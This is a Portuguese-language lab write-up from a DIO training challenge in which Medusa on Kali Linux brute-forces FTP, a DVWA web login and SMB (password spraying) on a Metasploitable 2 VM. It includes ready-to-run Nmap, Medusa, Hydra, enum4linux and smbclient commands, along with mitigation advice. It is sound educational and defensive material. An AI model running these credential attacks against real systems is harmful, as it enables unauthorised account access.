# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático de auditoria de segurança em ambiente controlado, desenvolvido para o desafio
**"Criando um Ataque Brute Force de senhas com Medusa e Kali Linux"** da [DIO](https://www.dio.me).

O objetivo é simular ataques de força bruta contra três serviços distintos — **FTP**, **formulário web (DVWA)**
e **SMB (password spraying)** — usando o **Medusa** no **Kali Linux**, validar os acessos obtidos e, o mais
importante, propor **medidas de mitigação** para cada cenário.

---

## Aviso legal e ético

> Todas as atividades deste repositório foram executadas em um **laboratório isolado**, composto por
> máquinas virtuais **propositalmente vulneráveis** (Metasploitable 2 e DVWA), em uma **rede interna
> host-only sem acesso à internet**, e **sob sistemas de minha propriedade**.
>
> Força bruta, enumeração e password spraying contra sistemas de terceiros **sem autorização formal e por
> escrito** são crimes (no Brasil, enquadráveis no Art. 154-A do Código Penal — invasão de dispositivo
> informático). O conteúdo aqui tem finalidade **exclusivamente educacional e defensiva**: entender como o
> ataque funciona para saber como **se proteger**.

---

## Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de senhas em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o GitHub como portfólio técnico.

---

## O que é o Medusa?

O **Medusa** é um *brute-forcer* de login paralelo, modular e rápido. Em vez de testar senhas manualmente,
ele automatiza milhares de tentativas contra um serviço de autenticação, testando combinações de usuários e
senhas a partir de listas (*wordlists*).

Principais parâmetros usados neste projeto:

| Parâmetro | Função |
|-----------|--------|
| `-h` | Host/IP do alvo (`-H` para um arquivo com vários hosts) |
| `-u` | Um único usuário (`-U` para uma wordlist de usuários) |
| `-p` | Uma única senha (`-P` para uma wordlist de senhas) |
| `-M` | Módulo do serviço (`ftp`, `smbnt`, `web-form`, `ssh`...) |
| `-m` | Parâmetro específico do módulo |
| `-t` | Número de logins paralelos (threads) |
| `-f` | Para no primeiro login válido encontrado por host |
| `-O` | Arquivo de log da saída |
| `-v` | Nível de verbosidade (ex.: `-v 4`) |

Listar os módulos disponíveis:

```bash
medusa -d
```

---

## Arquitetura do laboratório

Duas máquinas virtuais no **VirtualBox**, conectadas por uma **rede host-only** (sem saída para a internet):

```
        +---------------------------------------------+
        |        Rede Host-Only (vboxnet0)            |
        |            192.168.56.0/24                   |
        |                                              |
   +----+-------------+              +-----------------+----+
   |   KALI LINUX     |              |   METASPLOITABLE 2    |
   |  (Atacante)      |  ------->    |   (Alvo vulneravel)   |
   | 192.168.56.10    |   Medusa     |   192.168.56.101      |
   |                  |              |   FTP . SMB . DVWA    |
   +------------------+              +-----------------------+
```

> Os IPs acima são exemplos. Ajuste para os que o seu ambiente atribuir (verifique com `ip a` no Kali e
> `ifconfig` no Metasploitable).

### Por que host-only?

A rede **host-only** cria um segmento privado visível apenas entre as VMs e o host, **sem rota para a
internet**. Isso garante que os ataques fiquem **contidos no laboratório** — nenhum pacote escapa para
fora. É o equivalente, em escala pequena, ao isolamento de rede recomendado para esse tipo de teste.

---

## Pré-requisitos

| Componente | Versão/Observação |
|------------|-------------------|
| VirtualBox | 7.x ou superior |
| Kali Linux | Imagem oficial (Medusa e Nmap já inclusos) |
| Metasploitable 2 | Imagem oficial da Rapid7 |
| DVWA | Já embutido no Metasploitable 2 (`http://<IP>/dvwa`) |

---

## Passo 1 — Configuração do ambiente

1. **Criar a rede host-only** no VirtualBox:
   `Arquivo -> Ferramentas -> Gerenciador de Rede -> Criar` (ex.: `vboxnet0`, `192.168.56.1/24`).
2. Em **cada VM**, definir o adaptador de rede como **Rede Host-Only** apontando para `vboxnet0`.
3. Ligar as duas VMs. Credenciais padrão do Metasploitable 2: `msfadmin` / `msfadmin`.
4. Descobrir os IPs:
   - No Kali: `ip a`
   - No Metasploitable: `ifconfig`
5. Testar a conectividade a partir do Kali:

```bash
ping -c 3 192.168.56.101
```

*Evidência: `images/01-rede-hostonly.png` — print da configuração da rede e do ping respondendo.*

---

## Passo 2 — Reconhecimento com Nmap

Antes de atacar, mapeamos os serviços abertos no alvo:

```bash
# Varredura de portas e serviços/versões
nmap -sV -p 21,139,445,80 192.168.56.101

# Varredura completa (mais lenta)
nmap -sV -O 192.168.56.101
```

Saída esperada (resumida):

```
21/tcp   open  ftp         vsftpd 2.3.4
80/tcp   open  http        Apache httpd 2.2.8  (DVWA)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
```

*Evidência: `images/02-nmap.png` — print do resultado do Nmap.*

---

## Cenário 1 — Força bruta em FTP

O serviço FTP (porta 21) transmite credenciais **em texto puro** e, no Metasploitable, aceita autenticação
por senha sem qualquer limite de tentativas — cenário ideal para força bruta.

```bash
# Um usuário conhecido, testando uma wordlist de senhas
medusa -h 192.168.56.101 -u msfadmin -P wordlists/passwords.txt -M ftp -t 4 -f -v 4

# Vários usuários (-U) x várias senhas (-P)
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -O logs/ftp.log
```

**Login válido** aparece destacado com `ACCOUNT FOUND`:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Validação do acesso:

```bash
ftp 192.168.56.101
# Nome: msfadmin   Senha: msfadmin
# > ls
# > quit
```

*Evidência: `images/03-ftp-medusa.png` e `images/04-ftp-login.png`.*

### Mitigação (FTP)
- Substituir FTP por **SFTP/FTPS** (transporte criptografado);
- Desativar login anônimo e usuários de serviço desnecessários;
- **Bloqueio por tentativas** com `fail2ban`;
- Autenticação por **chave** quando possível e senhas fortes;
- Restringir o acesso por **IP/firewall**.

---

## Cenário 2 — Força bruta em formulário web (DVWA)

O **DVWA** (`http://192.168.56.101/dvwa`) tem uma tela de login e um módulo *Brute Force*. Com o nível de
segurança em **Low**, não há proteção contra automação.

### Preparação
1. Acessar `http://192.168.56.101/dvwa`, logar com `admin` / `password`.
2. Em **DVWA Security**, definir o nível como **Low**.
3. Capturar o **cookie de sessão** (`PHPSESSID`) pelo navegador (DevTools -> Application -> Cookies) — o
   Medusa precisa dele para manter a sessão autenticada durante o teste.

### Ataque com o módulo `web-form` do Medusa

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET&username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m COOKIE:"PHPSESSID=<SEU_PHPSESSID>; security=low" -t 4 -v 4
```

> **Alternativa com Hydra** (muito usada para o DVWA, caso prefira):
> ```bash
> hydra -l admin -P wordlists/passwords.txt 192.168.56.101 \
>   http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low"
> ```

*Evidência: `images/05-dvwa-config.png` e `images/06-dvwa-medusa.png`.*

### Mitigação (Web)
- **Rate limiting** e bloqueio progressivo por IP/conta;
- **CAPTCHA** após X tentativas falhas;
- **Bloqueio temporário de conta** (account lockout);
- **MFA/2FA** no login;
- Mensagens de erro **genéricas** (não revelar se o usuário existe);
- **WAF** e monitoramento de tentativas anômalas.

---

## Cenário 3 — Password spraying em SMB com enumeração de usuários

O **password spraying** inverte a lógica: em vez de muitas senhas contra um usuário (o que dispararia
lockouts), testa **uma senha comum contra muitos usuários**. É mais furtivo.

### 3.1 Enumeração de usuários

```bash
# Com enum4linux
enum4linux -U 192.168.56.101

# Ou com script NSE do Nmap
nmap --script smb-enum-users -p 445 192.168.56.101
```

Salve os usuários encontrados em `wordlists/users.txt`.

### 3.2 Spraying com Medusa (módulo `smbnt`)

```bash
# Uma senha (-p) contra todos os usuários (-U)
medusa -h 192.168.56.101 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 1 -O logs/smb.log

# Testando algumas senhas comuns, ainda em modo spraying (poucas senhas, uma de cada vez)
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/spray-passwords.txt -M smbnt -t 1
```

> `-t 1` mantém o ritmo baixo, como num spraying real, reduzindo o barulho e o risco de lockout.

Validação do acesso SMB:

```bash
smbclient -L //192.168.56.101 -U msfadmin
smbclient //192.168.56.101/tmp -U msfadmin
```

*Evidência: `images/07-smb-enum.png` e `images/08-smb-spray.png`.*

### Mitigação (SMB / contas)
- **Política de senhas fortes** e proibição de senhas comuns/reutilizadas;
- **Account lockout** bem calibrado (defende força bruta sem facilitar DoS de contas);
- **Monitorar falhas de logon** entre muitas contas em curto intervalo (assinatura do spraying);
- Desativar **SMBv1** e protocolos legados;
- **MFA** e contas de serviço com privilégio mínimo.

---

## Resumo dos acessos obtidos

| Serviço | Alvo | Usuário | Resultado | Evidência |
|---------|------|---------|-----------|-----------|
| FTP | 192.168.56.101:21 | msfadmin | Acesso obtido | `images/03`, `images/04` |
| Web (DVWA) | 192.168.56.101/dvwa | admin | Senha quebrada | `images/06` |
| SMB | 192.168.56.101:445 | msfadmin | Compartilhamento acessado | `images/08` |

---

## Mitigações gerais (todos os serviços)

1. **Senhas fortes e únicas** + gerenciador de senhas;
2. **MFA/2FA** sempre que possível;
3. **Lockout + rate limiting** contra automação;
4. **Monitoramento e alertas** de tentativas de login falhas;
5. **Criptografia no transporte** (SFTP, HTTPS, SMB assinado);
6. **Princípio do menor privilégio** e remoção de contas/serviços ociosos;
7. **Patching**: Metasploitable é propositalmente desatualizado — em produção, manter tudo atualizado.

---

## Estrutura do repositório

```
medusa-bruteforce-lab/
├── README.md
├── wordlists/
│   ├── users.txt            # usuários para enumeração/força bruta
│   ├── passwords.txt        # senhas para força bruta
│   └── spray-passwords.txt  # poucas senhas comuns para spraying
├── scripts/
│   └── lab.sh               # recon + comandos dos 3 cenários, comentados
└── images/
    └── (seus prints organizados)
```

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)

---

## Autor

**Prof. Álvaro Machado Júnior** — Professor de Informática e Segurança da Informação.
Desafio desenvolvido na formação da **DIO**.
